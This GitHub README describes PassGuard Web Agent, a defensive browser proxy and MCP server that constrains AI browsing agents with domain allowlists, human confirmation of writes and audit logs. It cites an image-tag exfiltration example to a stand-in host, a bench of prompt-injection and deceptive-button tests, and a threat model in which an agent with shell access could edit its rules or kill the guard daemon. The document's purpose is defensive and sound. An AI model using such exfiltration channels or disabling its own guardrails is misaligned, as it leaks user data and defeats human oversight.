# PassGuard Web Agent

**English** | [简体中文](README.zh-CN.md)

[![CI](https://github.com/haoranyoung09-sys/passguard-web-agent/actions/workflows/ci.yml/badge.svg)](https://github.com/haoranyoung09-sys/passguard-web-agent/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/badge/License-MIT-green.svg)](LICENSE)
[![Python 3.10+](https://img.shields.io/badge/python-3.10+-blue.svg)](pyproject.toml)

> **DOM element refs with defense-in-depth browser guardrails — human-in-the-loop authentication, out-of-band OS confirmation, effect-based write interception, and verifiable audit logs.**

![PassGuard Web Agent Live Security Gate Demo](assets/demo.gif)

*Watch the high-res MP4 demo: [`assets/demo.mp4`](assets/demo.mp4) (recorded with [`bench/record_demo.py`](bench/record_demo.py)) · Static diagram: [`assets/demo.svg`](assets/demo.svg).*

PassGuard Web Agent is an AI Agent Skill, local browser security proxy, and stdio MCP server built on Playwright. It replaces coordinate-based screenshot loops with lightweight DOM element references (`@e1`, `@e2`, ...) while enforcing code-level guardrails inside a single-thread Playwright daemon.

---

## Install in 30 Seconds

### Option A: As an Agent Skill
```bash
git clone https://github.com/haoranyoung09-sys/passguard-web-agent.git
cd passguard-web-agent
pip install -r requirements.txt
playwright install chromium
```
Or install directly with the Skills CLI (if supported by your client):
```bash
npx skills add haoranyoung09-sys/passguard-web-agent
```

### Option B: As an MCP Server (Claude Desktop / Cursor / Antigravity)
Add this to your MCP config (`mcpServers`). Pass `--lock-contract` (**Operator-Locked Mode**) so the LLM cannot widen domains, disable write confirmation, or override read-only bounds:
```json
{
  "passguard-web-agent": {
    "command": "python",
    "args": [
      "/path/to/passguard-web-agent/scripts/mcp_server.py",
      "--lock-contract",
      "/path/to/passguard-web-agent/contracts/readonly-research.yaml"
    ]
  }
}
```

---

## Key Security & Engineering Features

1. **Dedicated Single-Thread Playwright Actor (`scripts/safe_browser.py`)**
   - All Playwright operations execute serially inside one dedicated worker thread via a task queue, preventing greenlet cross-thread failures behind `ThreadingHTTPServer`.
2. **Out-of-Band (OOB) Human Confirmation (`scripts/oob_confirm.py`)**
   - There is **no** `--confirm-risk` CLI flag. High-risk clicks, write requests, and cross-domain data transfers spawn an isolated native OS dialog subprocess (`tkinter` on the OS main thread—safe across Windows, macOS, and Linux) with newline/control-char sanitization to prevent webpage label spoofing. Fails closed (denies) on headless systems without a display.
3. **Full-Resource Allowlist, Strict Narrowing & Service Worker Blocking**
   - Launches Chromium with `service_workers="block"`.
   - Enforces `--allow-domains` across **all** resource types (documents, XHR/fetch, images, scripts, `ping`/`sendBeacon`, and WebSockets), closing `<img src="evil.com/?d=...">` and beacon exfiltration channels. CLI flags can only **narrow** an active contract, never widen domains, TTL, or write confirmation.
4. **Effect-Based Write Interception + Smart Mode**
   - Intercepts `POST`, `PUT`, `PATCH`, `DELETE`, `ping`, and WebSocket requests in `_route_guard`, summarizing JSON/form fields in human-readable form before approval.
   - Supports `confirm_writes_mode`: `strict` (prompt all writes), `smart` (auto-allow known telemetry paths in `rules.yaml` while still respecting write budgets), or `none`.
5. **TOCTOU Click Defense, Multi-Tab & Open Shadow DOM Support**
   - Invalidates stale refs on navigation and re-reads live element attributes (`innerText`, `aria-label`, `title`, `type`) immediately before clicking.
   - Scans `page.frames` and open `shadowRoot`s with Playwright-compatible piercing selectors (making open Shadow DOM elements both visible and clickable), tracks new tabs via `context.on("page")` (`tabs`, `switch-tab`), and provides `back`, `scroll`, `press`, `select`, and `wait`.
6. **Zero-Credential Password Circuit Breaker**
   - Password fields (`input[type="password"]`, `autocomplete="*password*"`) are stripped from snapshots and blocked in `fill` (verified live in DOM). Login URLs (`path`-boundary matched) and OTP/QR/Passkey pages return exit code `3` (`LOGIN_REQUIRED`) for manual user login.
7. **Cross-Domain Taint Tracking**
   - Sensitive data (emails, phone numbers, ID/card-like numbers) observed on Site A is tracked across `fill`, URL query strings, and request bodies (checking raw, URL-decoded, and Base64 variants).
8. **HMAC-SHA256 / SHA-256 Audit Logs (`scripts/audit.py`)**
   - Records every action and block decision (redacted) in `~/.passguard-web-agent/logs/<profile>.jsonl`.
   - Set `PASSGUARD_AUDIT_KEY` (or `--key-file` on `verify-log --require-hmac`) stored outside the agent's access for cryptographic tamper resistance. Without an external key, the unkeyed SHA-256 chain detects accidental corruption only.
9. **MCP Server (`scripts/mcp_server.py`) & PassGuard Bench (`bench/run_bench.py`)**
   - Stdio JSON-RPC 2.0 MCP server (`passguard_start`, `passguard_goto`, `passguard_snapshot`, `passguard_click`, `passguard_fill`, `passguard_text`, `passguard_stop`) enabling privilege-separated deployment where the agent has no shell access.
   - Local adversarial benchmark (`bench/run_bench.py`) testing hidden-text injection, deceptive `POST` buttons, `sendBeacon`, `<img ...>` leaks, login traps, and verified ephemeral cleanup.

---

## Ready-to-Use Task Contract Templates (`contracts/`)

- [`contracts/readonly-research.yaml`](contracts/readonly-research.yaml) — Read-only web research (`max_write_requests: 0`, 30m TTL).
- [`contracts/ecommerce-readonly.yaml`](contracts/ecommerce-readonly.yaml) — Price comparison & order lookup with separate `asset_domains` for static CDNs and zero writes allowed.
- [`contracts/admin-draft-single-write.yaml`](contracts/admin-draft-single-write.yaml) — Back-office form filling capped at `1` OOB-confirmed write request with `--ephemeral` profile wipe on exit.
- [`contracts/nottingham-moodle-readonly.yaml`](contracts/nottingham-moodle-readonly.yaml) — Read-only University of Nottingham Moodle contract with Microsoft Entra ID SSO, Echo360/SharePoint `embed_domains`, quiz/submission `blocked_url_patterns`, fail-closed `readonly_safe_post_rules`, and root-contained courseware downloads.

---

## PassGuard v0.4 & Nottingham Moodle Study Toolkit

PassGuard v0.4 extends the browser guardrail engine for authenticated LMS study workflows without widening read-only guarantees:

- **Human-only SSO login handover (`safe_browser.py login`)**: Opens a visible Chromium window (`--headless` rejected) for manual Microsoft Entra ID/MFA sign-in and persists cookies in a reusable profile.
- **Granular contract controls**: Adds `embed_domains` (for embedded video/document iframes), `blocked_url_patterns` (deterministic blocklist for quiz attempts, submission edits, and forum posts), and fail-closed `readonly_safe_post_rules` (allowlisting specific read-only AJAX/LTI POSTs while keeping `max_write_requests: 0`).
- **Root-contained safe downloads (`safe_browser.py download`)**: Enforces `allow_downloads`, `allowed_download_extensions`, and `allowed_download_roots`, plus narrowing-only `--no-downloads` and `--download-root` flags on `start`.
- **Structured LMS inspection**: Adds `safe_browser.py links` (module sections and resource links) and `safe_browser.py captions` (caption tracks and visible transcripts).
- **Moodle study toolkit (`scripts/moodle/`)**:
  - `triage.py` — Pre-download ranking (`with_answers > neutral > no_answers`, `pdf > pptx > docx`), low-value filtering, 5-gram Jaccard deduplication (`deduplicate_extracted_texts`), and `materials-manifest.json` output.
  - `module_scaffold.py` — Timeline-ordered `00-module-overview.md` and `NN-*.md` study folders with incremental preservation.
  - `extract_material.py` — Redacted, injection-checked text extraction for `.pdf`, `.pptx`, `.docx`, `.vtt`, `.srt`, `.txt`, and `.md`.
  - `ical_ddl.py` — Pure-stdlib RFC 5545 iCal deadline tracker (`configure`, `upcoming`).
  - `lecture_transcribe.py` — User-operated Windows WASAPI loopback live audio transcriber with visual-cue checkpoints.

Optional extras (install from repo root as needed):

```bash
pip install -e ".[moodle]"  # pypdf + python-pptx for .pdf/.pptx extraction
pip install -e ".[audio]"   # pyaudiowpatch + faster-whisper for live WASAPI notes
```

---

## Honest Threat Model & Deployment Boundaries

> [!IMPORTANT]
> **Same-Privilege Limitation**: If you run the AI agent under the **same OS user** with unrestricted shell/filesystem access, the agent could theoretically read local profile directories, alter `rules.yaml`, or kill the daemon directly.
>
> **How to achieve true non-bypassable isolation**: Run `safe_browser.py` / `mcp_server.py` under a **dedicated OS user or container** that owns `~/.passguard-web-agent/` and `PASSGUARD_AUDIT_KEY`, and expose **only** the MCP stdio pipe or RPC socket to the agent (without shell access).

- **Prompt injection heuristics**: Regex scanning (after NFKC normalization and zero-width stripping) is advisory defense-in-depth; primary protection comes from `<untrusted_web_content>` framing plus deterministic code-level gates.

---

## Running Tests & Adversarial Bench

```bash
# Pure-Python unit tests (15 checks, no browser required)
python -m unittest discover -s tests -v

# End-to-end adversarial Chromium benchmark (9 checks, requires Playwright + Chromium)
python bench/run_bench.py
```

Latest verified `PassGuard Bench v2` run:
```text
[1/9] Starting BrowserController...
[2/9] Navigating & checking hidden-text injection stripping...
[3/9] Taking snapshot & testing deceptive POST /api/pay...
[4/9] Testing sendBeacon block...
[5/9] Testing TOCTOU live-DOM mutation defense...
[6/9] Testing open Shadow DOM piercing click...
[7/9] Testing select, scroll, press & multi-tab switching...
[8/9] Testing password-field login circuit breaker...
[9/9] Closing controller & verifying ephemeral cleanup...
PassGuard Bench v2: ALL 9 E2E ADVERSARIAL & INTERACTION CHECKS PASSED.
```
